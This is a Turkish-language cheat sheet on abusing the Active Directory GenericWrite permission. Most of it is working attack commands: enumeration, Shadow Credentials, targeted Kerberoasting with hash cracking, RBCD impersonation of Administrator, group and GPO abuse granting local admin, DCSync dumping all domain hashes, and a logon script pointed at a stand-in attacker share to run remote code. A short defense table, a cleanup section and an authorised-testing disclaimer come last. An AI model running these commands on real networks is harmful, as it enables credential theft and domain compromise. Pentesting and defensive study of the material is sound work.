# 🔐 Active Directory — GenericWrite ACL Cheat Sheet

> **GenericWrite** yetkisi — bir kullanıcıya AD nesnesinin **yazılabilir tüm özniteliklerini değiştirme** izni verir.  
> WriteOwner'dan farklı olarak, nesne sahibini değiştirmeye gerek yoktur — öznitelikler doğrudan değiştirilebilir.

---

## 📌 Keşif (Enumeration)

### Tüm GenericWrite Yetkilerini Bulma
```powershell
Get-DomainObjectAcl | Where-Object {$_.ActiveDirectoryRights -eq "GenericWrite"} |
  Select-Object @{Name="PrincipalName"; Expression={Convert-SidToName $_.SecurityIdentifier}},
                @{Name="ObjectSid"; Expression={Convert-SidToName $_.ObjectSid}},
                ActiveDirectoryRights -Unique
```

### Belirli Bir Nesnede GenericWrite Arama
```powershell
Get-DomainObjectAcl -Identity "jkimmich" |
  Where-Object {$_.ActiveDirectoryRights -match "GenericWrite"} |
  Select-Object @{Name="PrincipalName"; Expression={Convert-SidToName $_.SecurityIdentifier}},
                ActiveDirectoryRights -Unique
```

### Belirli Bir Kullanıcının Hangi Nesneler Üzerinde GenericWrite Yetkisine Sahip Olduğunu Bulma
```powershell
$sid = Convert-NameToSid "attacker_user"
Get-DomainObjectAcl | Where-Object {
    $_.ActiveDirectoryRights -match "GenericWrite" -and
    $_.SecurityIdentifier -eq $sid
} | Select-Object ObjectDN, ActiveDirectoryRights
```

### BloodHound ile
```
BloodHound → Node Search → attacker_user → Outbound Object Control → GenericWrite
```

---

## ⚔️ İstismar — Hedefe Göre

---

### 👤 Hedef: Kullanıcı (User Object)

#### A) Shadow Credentials (En Etkili Yöntem)
`msDS-KeyCredentialLink` özniteliğini değiştirerek sertifika tabanlı kimlik doğrulaması elde etme:
```powershell
# Whisker ile
Whisker.exe add /target:jkimmich

# Sonuç: Rubeus için komut çıktısı verilecektir
Rubeus.exe asktgt /user:jkimmich /certificate:<base64> /password:<pass> /domain:domain.local /ptt

# TGT'den NTLM hash alma
Rubeus.exe asktgt ... /getcredentials
```

#### B) Targeted Kerberoasting
`servicePrincipalName` özniteliğini ekleyip Kerberoasting gerçekleştirme:
```powershell
# SPN ekle
Set-DomainObject -Identity "jkimmich" -Set @{servicePrincipalName="fake/spn"}

# Kerberoasting yap
Get-DomainSPNTicket -Identity "jkimmich" | Export-Csv hash.csv

# Hash değerini kır
hashcat -m 13100 hash.csv /usr/share/wordlists/rockyou.txt

# Sonrasında SPN'i temizle (cleanup)
Set-DomainObject -Identity "jkimmich" -Clear servicePrincipalName
```

#### C) Scriptpath / Oturum Açma Betiğini Değiştirme
```powershell
# Kullanıcının oturum açma betiğini değiştir
Set-DomainObject -Identity "jkimmich" -Set @{scriptpath="\\attacker\share\evil.ps1"}
```

---

### 🖥️ Hedef: Bilgisayar (Computer Object)

#### Resource-Based Constrained Delegation (RBCD)
```powershell
# Sahte bilgisayar hesabı oluştur (MachineAccountQuota > 0 gereklidir)
New-MachineAccount -MachineAccount "FakePC" `
                   -Password (ConvertTo-SecureString "P@ss123!" -AsPlainText -Force)

# FakePC'nin SID değerini al
$fakeSID = Get-DomainComputer "FakePC" -Properties objectsid | Select -Expand objectsid

# Hedef bilgisayarın msDS-AllowedToActOnBehalfOfOtherIdentity özniteliğini değiştir
$SD = New-Object Security.AccessControl.RawSecurityDescriptor `
      -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$fakeSID)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)

Set-DomainObject -Identity "TARGETPC$" `
                 -Set @{'msds-allowedtoactonbehalfofotheridentity' = $SDBytes}

# FakePC'nin hash değerini al
Rubeus.exe hash /password:P@ss123! /user:FakePC$ /domain:domain.local

# S4U2Self + S4U2Proxy ile Administrator bileti al
Rubeus.exe s4u /user:FakePC$ /rc4:<NTLM_HASH> `
              /impersonateuser:Administrator `
              /msdsspn:cifs/TARGETPC.domain.local /ptt

# Doğrulama / Çalıştırma
ls \\TARGETPC.domain.local\C$
```

#### Shadow Credentials (Bilgisayar İçin)
```powershell
Whisker.exe add /target:TARGETPC$
Rubeus.exe asktgt /user:TARGETPC$ /certificate:<base64> /password:<pass> /ptt
```

---

### 🏢 Hedef: Grup (Group Object)

#### Kendinizi Gruba Ekleme
```powershell
# GenericWrite → member özniteliğini değiştir
Add-DomainGroupMember -Identity "IT Admins" -Members "attacker_user"

# Kontrol etme
Get-DomainGroupMember -Identity "IT Admins"
```

---

### 📜 Hedef: GPO (Group Policy Object)

```powershell
# GPO özniteliklerini değiştirme
# SharpGPOAbuse ile anlık görev (immediate task) ekleme
SharpGPOAbuse.exe --AddComputerTask `
                  --TaskName "Update" `
                  --Author "NT AUTHORITY\SYSTEM" `
                  --Command "cmd.exe" `
                  --Arguments "/c net localgroup administrators attacker_user /add" `
                  --GPOName "Default Domain Policy"

# GPO yenileme (ilkeyi tetikleme)
gpupdate /force
```

---

### 🔑 Hedef: Domain Nesnesi (DCSync)

```powershell
# Domain nesnesinde GenericWrite varsa DS-Replication yetkisi ekle
Add-DomainObjectAcl -TargetIdentity "DC=domain,DC=local" `
                    -PrincipalIdentity "attacker_user" `
                    -Rights DCSync

# Mimikatz ile
lsadump::dcsync /domain:domain.local /user:krbtgt
lsadump::dcsync /domain:domain.local /all /csv

# Impacket ile (Linux)
secretsdump.py domain.local/attacker_user:password@DC_IP
```

---

## 🔄 Tam Saldırı Zinciri (Attack Chain)

```
GenericWrite yetkisi
    │
    ├──► Kullanıcı hedefi
    │       ├── Shadow Credentials → TGT → NTLM hash
    │       ├── SPN ekle → Kerberoast → Crack
    │       └── Oturum Açma Betiği (Logon Script) → Kod Çalıştırma
    │
    ├──► Bilgisayar hedefi
    │       ├── RBCD → S4U2Proxy → Yönetici Taklidi (Impersonation)
    │       └── Shadow Credentials → Bilgisayar hesabını ele geçirme
    │
    ├──► Grup hedefi
    │       └── member değiştir → Yetkili gruba dahil ol
    │
    ├──► GPO hedefi
    │       └── Görev/Betik ekle → RCE / Kalıcılık (Persistence)
    │
    └──► Domain hedefi
            └── DCSync yetkisi ekle → Tüm hash'leri çekme
```

---

## 🧹 Temizlik (Cleanup)

```powershell
# SPN'i sil
Set-DomainObject -Identity "jkimmich" -Clear servicePrincipalName

# RBCD'yi sil
Set-DomainObject -Identity "TARGETPC$" -Clear msds-allowedtoactonbehalfofotheridentity

# Gruptan çıkma
Remove-DomainGroupMember -Identity "IT Admins" -Members "attacker_user"

# Shadow Credential kaydını sil
Whisker.exe remove /target:jkimmich /deviceid:<GUID>

# DCSync yetkisini geri al
Remove-DomainObjectAcl -TargetIdentity "DC=domain,DC=local" `
                       -PrincipalIdentity "attacker_user" `
                       -Rights DCSync
```

---

## 🛡️ Savunma (Defense)

| Kontrol | Açıklama |
|--------|----------|
| **msDS-KeyCredentialLink izleme** | Shadow Credentials saldırılarını tespit etmek |
| **SPN değişikliklerini izleme** | Targeted Kerberoasting saldırılarını tespit etmek |
| **RBCD özniteliklerini izleme** | `msDS-AllowedToActOnBehalfOfOtherIdentity` değişikliklerini takip etmek |
| **MachineAccountQuota = 0** | Sahte bilgisayar hesabı oluşturulmasını engellemek |
| **Protected Users Grubu** | Delegasyon saldırılarından korunmak |
| **Credential Guard** | NTLM hash'lerinin elde edilmesini engellemek |
| **Tiered Admin Modeli** | GenericWrite yetkisinin yayılmasını sınırlandırmak |

### İzleme İçin Event ID'ler
```
5136 → AD özniteliğinin değiştirilmesi (SPN, member, RBCD, KeyCredential)
4769 → Kerberos servis bileti talebi (Kerberoasting)
4662 → AD nesnesine erişim
4741 → Yeni bilgisayar hesabı oluşturulması (sahte makine hesabı)
```

---

## 🔧 Kullanılan Araçlar

| Araç | İşlev |
|------|----------|
| `PowerView` | Keşif, öznitelik değişikliği |
| `BloodHound` | Saldırı yolu görselleştirme |
| `Whisker` | Shadow Credentials (`msDS-KeyCredentialLink`) |
| `Rubeus` | Kerberoasting, TGT, S4U |
| `SharpGPOAbuse` | GPO manipülasyonu |
| `Impacket` | Linux üzerinden DCSync, S4U |
| `Mimikatz` | DCSync, Pass-the-Hash |
| `StandIn` | RBCD, SPN manipülasyonu |

---

## ⚖️ GenericWrite vs WriteOwner — Karşılaştırma

| Özellik | GenericWrite | WriteOwner |
|-----------|-------------|------------|
| Nesne sahibini değiştirme | ❌ | ✅ |
| Öznitelikleri değiştirme | ✅ | ❌ (WriteDACL sonrası) |
| Adım sayısı | Az (doğrudan) | Çok (zincir gerekir) |
| Shadow Credentials | ✅ | ✅ (WriteDACL sonrası) |
| RBCD | ✅ | ✅ (WriteDACL sonrası) |
| Kerberoasting | ✅ | ✅ (WriteDACL sonrası) |

---

*Bu cheat sheet yalnızca yetkili sızma testi ortamlarında kullanılmak üzere hazırlanmıştır.*
